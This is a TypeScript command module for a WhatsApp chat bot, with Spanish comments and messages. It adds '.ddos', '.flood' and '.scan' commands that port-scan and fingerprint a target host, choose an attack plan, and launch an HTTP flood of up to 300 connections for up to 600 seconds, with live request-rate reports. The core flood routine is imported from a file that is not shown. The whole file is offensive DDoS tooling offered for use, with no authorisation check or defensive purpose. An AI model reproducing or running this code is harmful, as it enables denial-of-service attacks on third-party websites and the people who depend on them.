import { normalizar, escanear, huella, flood, statsVacias, informe, type Objetivo } from '../lib/ddos-core.ts';

export const command = ['ddos', 'flood', 'scan'];
export const category = 'tools';
export const description = 'Escanea puertos y lanza un flood HTTP contra una URL.';
export const owner = true;
export const needsGroupMetadata = false;

const MAX_CONNS = 300;
const MAX_SEG = 600;
const MAX_JOBS = 2;

const trabajos = new Map<string, { ctrl: AbortController; inicio: number }>();

const dormir = (ms: number) => new Promise((r) => setTimeout(r, ms));

async function editar(sock: any, chat: string, key: any, texto: string) {
    try { await sock.sendMessage(chat, { text: texto, edit: key }); } catch { }
}

function elegirPlan(abiertos: number[], huellas: any[], objetivo: Objetivo) {
    let conns = 60, seg = 120;
    const notas: string[] = [];

    if (!abiertos.length) {
        notas.push('⚠️ Sin puertos abiertos: puede tener el firewall cerrado. Uso el puerto del enlace igual.');
        conns = 40;
    }
    const cf = huellas.find((h) => h.tipo === 'cloudflare');
    if (cf) { notas.push('☁️ Cloudflare delante: el ataque irá al borde, no al origen.'); conns = 100; }

    if (huellas.some((h) => h.puerto === 8080 || h.puerto === 8443)) {
        notas.push('🎮 Puertos de panel de juegos abiertos (8080/8443).');
    }
    if (huellas.some((h) => h.puerto === 3306)) notas.push('🗄️ MySQL expuesto.');
    if (huellas.some((h) => h.puerto === 22)) notas.push('🔐 SSH expuesto.');

    return { conns, seg, notas };
}

export default async function (sock: any, msg: any, extra: any) {
    const chat: string = msg.from;
    const args: string[] = extra.args || [];
    const sub = (args[0] || '').toLowerCase();

    // .ddos stop
    if (sub === 'stop' || sub === 'parar') {
        const job = trabajos.get(chat);
        if (!job) return msg.reply('*No hay ningún ataque activo en este chat.*');
        job.ctrl.abort();
        trabajos.delete(chat);
        return msg.reply('🛑 *Ataque detenido.*');
    }

    if (!args[0]) {
        return msg.reply(
            '*🌊 DDoS / escáner*\n\n' +
            '`.ddos <url>` — escanea y ataca con plan automático\n' +
            '`.ddos <url> <conns> <seg>` — manual (máx 300 conns / 600 s)\n' +
            '`.ddos stop` — corta el ataque de este chat\n' +
            '`.scan <host>` — solo escaneo de puertos'
        );
    }

    const objetivo = normalizar(args[0]);
    if (!objetivo) return msg.reply('❌ URL inválida. Ejemplo: `.ddos ejemplo.com`');

    // .scan
    if (extra.command === 'scan') {
        const enviado = await sock.sendMessage(chat, { text: `🔍 *Escaneando* ${objetivo.host} …` }, { quoted: msg });
        const abiertos = await escanear(objetivo.host);
        if (!abiertos.length) return editar(sock, chat, enviado.key, `🔍 *${objetivo.host}*\n\nSin puertos abiertos de la lista común.`);
        const huellas = await Promise.all(abiertos.map((p) => huella(objetivo.host, p)));
        const lineas = huellas.map((h) =>
            `• \`${h.puerto}\` ${h.server || 'servicio desconocido'}${h.title ? ` — _${h.title}_` : ''}`);
        return editar(sock, chat, enviado.key, `🔍 *${objetivo.host}*\n\n${lineas.join('\n')}`);
    }

    if (trabajos.size >= MAX_JOBS) {
        return msg.reply(`⏳ Ya hay *${trabajos.size}* ataques en curso. Espera o usa \`.ddos stop\`.`);
    }

    // 1) Reconocimiento
    const panel = await sock.sendMessage(chat, { text: `🔍 *Reconociendo* ${objetivo.host} …` }, { quoted: msg });
    const abiertos = await escanear(objetivo.host);
    const huellas = abiertos.length ? await Promise.all(abiertos.map((p) => huella(objetivo.host, p))) : [];
    const plan = elegirPlan(abiertos, huellas, objetivo);

    let conns = Math.min(Number(args[1]) || plan.conns, MAX_CONNS);
    let seg = Math.min(Number(args[2]) || plan.seg, MAX_SEG);
    conns = Math.max(conns, 5);
    seg = Math.max(seg, 10);

    const puertoReal = abiertos.includes(objetivo.puerto) ? objetivo.puerto : (abiertos[0] || objetivo.puerto);
    const tlsReal = [443, 8443, 2083, 2087].includes(puertoReal);
    const destino: Objetivo = { ...objetivo, puerto: puertoReal, tls: tlsReal };

    const recon = [
        `🎯 *${objetivo.host}*`,
        abiertos.length ? `🔓 Puertos: ${abiertos.map((p) => `\`${p}\``).join(', ')}` : '🔓 Puertos: ninguno',
        huellas.length ? `🖥️ Servidor: ${huellas.map((h) => h.server || '?').join(' / ')}` : '',
        ...plan.notas,
        '',
        `⚙️ *Plan:* ${conns} conexiones · ${seg} s · puerto ${puertoReal}${tlsReal ? ' (TLS)' : ''}`,
        '▶️ _Arrancando…_',
    ].filter(Boolean).join('\n');
    await editar(sock, chat, panel.key, recon);

    // 2) Ataque
    const ctrl = new AbortController();
    trabajos.set(chat, { ctrl, inicio: Date.now() });

    const stats = statsVacias();
    let ultimo = '';
    const tick = (s: any) => {
        const seg_ = Math.max((Date.now() - s.inicio) / 1000, 1);
        const texto = `${recon.split('\n\n')[0]}\n\n🔥 *${s.total}* pet. (\`${(s.total / seg_).toFixed(0)}/s\`) · ✅ ${s.ok} · ⏳ ${s.r429} · ⚠️ ${s.err}`;
        if (texto !== ultimo) { ultimo = texto; void editar(sock, chat, panel.key, texto); }
    };

    try {
        await flood(destino, { conns, duracionMs: seg * 1000, stats, signal: ctrl.signal, onTick: tick });
    } catch (e: any) {
        await editar(sock, chat, panel.key, `${recon}\n\n❌ Error: ${e?.message || e}`);
        trabajos.delete(chat);
        return;
    }
    trabajos.delete(chat);

    // 3) Informe
    await editar(sock, chat, panel.key,
        `🏁 *Ataque terminado* — ${objetivo.host}:${puertoReal}\n\n${informe(stats, seg * 1000)}`);
    void dormir;
}
